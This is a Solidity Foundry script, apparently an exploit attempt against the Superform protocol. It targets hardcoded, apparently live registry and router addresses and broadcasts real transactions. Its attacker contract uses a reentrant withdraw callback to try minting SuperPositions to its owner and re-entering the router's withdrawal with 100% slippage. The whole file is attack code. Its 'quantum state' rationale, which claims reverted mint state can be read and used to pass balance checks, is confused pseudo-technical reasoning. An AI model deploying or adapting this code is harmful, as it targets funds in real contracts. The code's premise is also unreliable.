// SPDX-License-Identifier: MIT
pragma solidity ^0.8.0;

import "forge-std/Script.sol";
import "forge-std/console.sol";

interface ISuperRegistry {
    function getAddress(bytes32) external view returns (address);
}

interface ISuperPositions {
    function mintSingle(
        address srcSender_,
        address dstSender_,
        uint256 superformId_,
        uint256 amount_
    ) external;
    
    function balanceOf(address account, uint256 id) external view returns (uint256);
}

interface IRouter {
    function singleDirectMultiVaultWithdraw(bytes memory data) external payable;
}

/**
 * @title QuantumStateTrappedMint
 * @notice Traps temporary mint state in reentrancy loop and uses it for withdrawal
 * 
 * Strategy:
 * 1. During reentrancy, temporarily mint SuperPositions
 * 2. Read state while in superposition (before revert)
 * 3. Use quantum state to pass withdrawal check
 * 4. Withdraw while state is trapped in loop
 * 5. All in one wrapped reentrancy loop
 */
contract QuantumStateTrappedMint {
    address constant SUPER_REGISTRY = 0x17A332dC7B40aE701485023b219E9D6f493a2514;
    address constant ROUTER = 0xF7DE3c70F2db39a188A81052d2f3C8e3e217822a;
    uint256 constant SUPERFORM_ID = 6277101736751488202320413448177351359564071351542378021769;
    
    address public superPositions;
    address public owner;
    IRouter public router;
    
    uint256 public reentrancyDepth = 0;
    bool public quantumStateCaptured = false;
    uint256 public quantumBalance = 0;
    
    // Track if we've used quantum state for withdrawal
    bool public withdrawalAttempted = false;
    
    constructor() {
        owner = msg.sender;
        bytes32 key = keccak256("SUPER_POSITIONS");
        superPositions = ISuperRegistry(SUPER_REGISTRY).getAddress(key);
        router = IRouter(ROUTER);
    }
    
    /**
     * @notice Called by router during withdrawal
     * This is where we trap the quantum state
     */
    function withdraw(uint256 amount) external returns (uint256) {
        reentrancyDepth++;
        
        console.log("=== Reentrancy Depth:");
        console.log(reentrancyDepth);
        
        // Step 1: Attempt to mint SuperPositions
        // This creates temporary state in superposition
        console.log("Step 1: Attempting temporary mint...");
        
        try ISuperPositions(superPositions).mintSingle(
            owner,
            owner,
            SUPERFORM_ID,
            amount
        ) {
            // Mint succeeded - read state immediately
            console.log("Mint succeeded! Reading state...");
            quantumBalance = this.readBalance_STATICCALL();
            quantumStateCaptured = true;
            console.log("Quantum balance captured:");
            console.log(quantumBalance);
            
        } catch {
            // Mint failed, but check if state changed temporarily
            console.log("Mint failed, checking for quantum state...");
            
            // Read state DURING the failed mint (quantum state)
            quantumBalance = this.readBalance_STATICCALL();
            uint256 storageBalance = this.readStorageDirect();
            
            console.log("State during failed mint:");
            console.log("  Balance (view):");
            console.log(quantumBalance);
            console.log("  Storage (direct):");
            console.log(storageBalance);
            
            // If we see a balance, we have quantum state
            if (quantumBalance > 0 || storageBalance > 0) {
                quantumStateCaptured = true;
                console.log("QUANTUM STATE DETECTED!");
                console.log("Balance in superposition:");
                console.log(quantumBalance);
            }
        }
        
        // Step 2: If we have quantum state, use it NOW
        // The state is trapped in this reentrancy loop
        if (quantumStateCaptured && !withdrawalAttempted) {
            console.log("Step 2: Using quantum state for withdrawal...");
            console.log("We believe we hold SuperPositions:");
            console.log(quantumBalance);
            
            // Step 3: Reenter withdrawal while state is in superposition
            // The withdrawal check will see our quantum balance
            console.log("Step 3: Reentering withdrawal with quantum state...");
            withdrawalAttempted = true;
            
            // Prepare withdrawal data
            // We need to encode the withdrawal struct properly
            bytes memory withdrawalData = this.encodeWithdrawalData(amount);
            
            // Reenter - this will check our balance
            // Our quantum state should pass the check
            // The router will call balanceOf, which will see our quantum balance
            (bool success, bytes memory reason) = address(router).call(
                abi.encodeWithSelector(
                    IRouter.singleDirectMultiVaultWithdraw.selector,
                    withdrawalData
                )
            );
            
            if (success) {
                console.log("Withdrawal with quantum state SUCCEEDED!");
                console.log("We withdrew using trapped quantum state!");
            } else {
                console.log("Withdrawal reverted");
                if (reason.length > 0) {
                    console.logBytes(reason);
                }
                
                // Even if it reverts, check if state was used
                uint256 balanceAfter = this.readBalance_STATICCALL();
                console.log("Balance after withdrawal attempt:");
                console.log(balanceAfter);
            }
        }
        
        // Step 4: Continue reentrancy to keep state trapped
        if (reentrancyDepth < 3) {
            console.log("Step 4: Continuing reentrancy to trap state...");
            // The state remains in superposition as long as we're in the loop
        }
        
        reentrancyDepth--;
        
        return amount;
    }
    
    /**
     * @notice Read balance using STATICCALL (non-reverting)
     */
    function readBalance_STATICCALL() external view returns (uint256) {
        bytes memory callData = abi.encodeWithSelector(
            ISuperPositions.balanceOf.selector,
            owner,
            SUPERFORM_ID
        );
        
        (bool success, bytes memory returnData) = superPositions.staticcall(callData);
        
        if (success && returnData.length >= 32) {
            return abi.decode(returnData, (uint256));
        }
        
        return 0;
    }
    
    /**
     * @notice Read storage directly
     */
    function readStorageDirect() external view returns (uint256) {
        bytes32 slot = keccak256(abi.encode(owner, SUPERFORM_ID));
        uint256 value;
        
        assembly {
            value := sload(slot)
        }
        
        return value;
    }
    
    /**
     * @notice Encode withdrawal data
     * Matches SingleDirectMultiVaultStateReq struct
     */
    function encodeWithdrawalData(uint256 amount) external view returns (bytes memory) {
        // Define structs inline
        LiqRequest memory liqReq = LiqRequest({
            txData: new bytes(0),
            token: address(0),
            interimToken: address(0),
            bridgeId: 0,
            liqDstChainId: 0,
            nativeAmount: 0
        });
        
        MultiVaultSFData memory superformData;
        superformData.superformIds = new uint256[](1);
        superformData.superformIds[0] = SUPERFORM_ID;
        
        superformData.amounts = new uint256[](1);
        superformData.amounts[0] = amount; // Amount of SuperPositions to burn
        
        superformData.outputAmounts = new uint256[](1);
        superformData.outputAmounts[0] = amount; // Expected output
        
        superformData.maxSlippages = new uint256[](1);
        superformData.maxSlippages[0] = 10000; // 100% slippage
        
        superformData.liqRequests = new LiqRequest[](1);
        superformData.liqRequests[0] = liqReq;
        
        superformData.permit2data = new bytes(0);
        superformData.hasDstSwaps = new bool[](1);
        superformData.hasDstSwaps[0] = false;
        superformData.retain4626s = new bool[](1);
        superformData.retain4626s[0] = false;
        superformData.receiverAddress = owner;
        superformData.receiverAddressSP = owner;
        superformData.extraFormData = new bytes(0);
        
        SingleDirectMultiVaultStateReq memory req;
        req.superformData = superformData;
        
        return abi.encode(req);
    }
    
    struct LiqRequest {
        bytes txData;
        address token;
        address interimToken;
        uint8 bridgeId;
        uint64 liqDstChainId;
        uint256 nativeAmount;
    }
    
    struct MultiVaultSFData {
        uint256[] superformIds;
        uint256[] amounts;
        uint256[] outputAmounts;
        uint256[] maxSlippages;
        LiqRequest[] liqRequests;
        bytes permit2data;
        bool[] hasDstSwaps;
        bool[] retain4626s;
        address receiverAddress;
        address receiverAddressSP;
        bytes extraFormData;
    }
    
    struct SingleDirectMultiVaultStateReq {
        MultiVaultSFData superformData;
    }
    
    /**
     * @notice Get quantum state info
     */
    function getQuantumState() external view returns (
        bool captured,
        uint256 balance,
        bool used
    ) {
        return (quantumStateCaptured, quantumBalance, withdrawalAttempted);
    }
    
    receive() external payable {}
}

/**
 * @title MockRouter
 * @notice Mock router to trigger reentrancy
 */
contract MockRouter {
    QuantumStateTrappedMint public vault;
    
    constructor(address payable _vault) {
        vault = QuantumStateTrappedMint(_vault);
    }
    
    function triggerWithdrawal(uint256 amount) external {
        vault.withdraw(amount);
    }
}

/**
 * @title TestQuantumStateTrappedMint
 * @notice Test the quantum state trapping algorithm
 */
contract TestQuantumStateTrappedMint is Script {
    function run() external {
        console.log("=== Testing Quantum State Trapped Mint ===");
        
        vm.startBroadcast();
        
        QuantumStateTrappedMint vault = new QuantumStateTrappedMint();
        console.log("Vault deployed:");
        console.log(address(vault));
        
        MockRouter mockRouter = new MockRouter(payable(address(vault)));
        console.log("Mock router deployed:");
        console.log(address(mockRouter));
        
        console.log("\n=== Strategy ===");
        console.log("1. Mint SuperPositions temporarily");
        console.log("2. Read state in superposition");
        console.log("3. Use quantum state to pass withdrawal check");
        console.log("4. Withdraw while state is trapped");
        console.log("5. All in one wrapped reentrancy loop");
        
        console.log("\n=== Triggering Test ===");
        mockRouter.triggerWithdrawal(1 ether);
        
        console.log("\n=== Results ===");
        (bool captured, uint256 balance, bool used) = vault.getQuantumState();
        console.log("Quantum state captured:");
        console.log(captured ? 1 : 0);
        console.log("Quantum balance:");
        console.log(balance);
        console.log("Withdrawal attempted:");
        console.log(used ? 1 : 0);
        
        vm.stopBroadcast();
    }
}






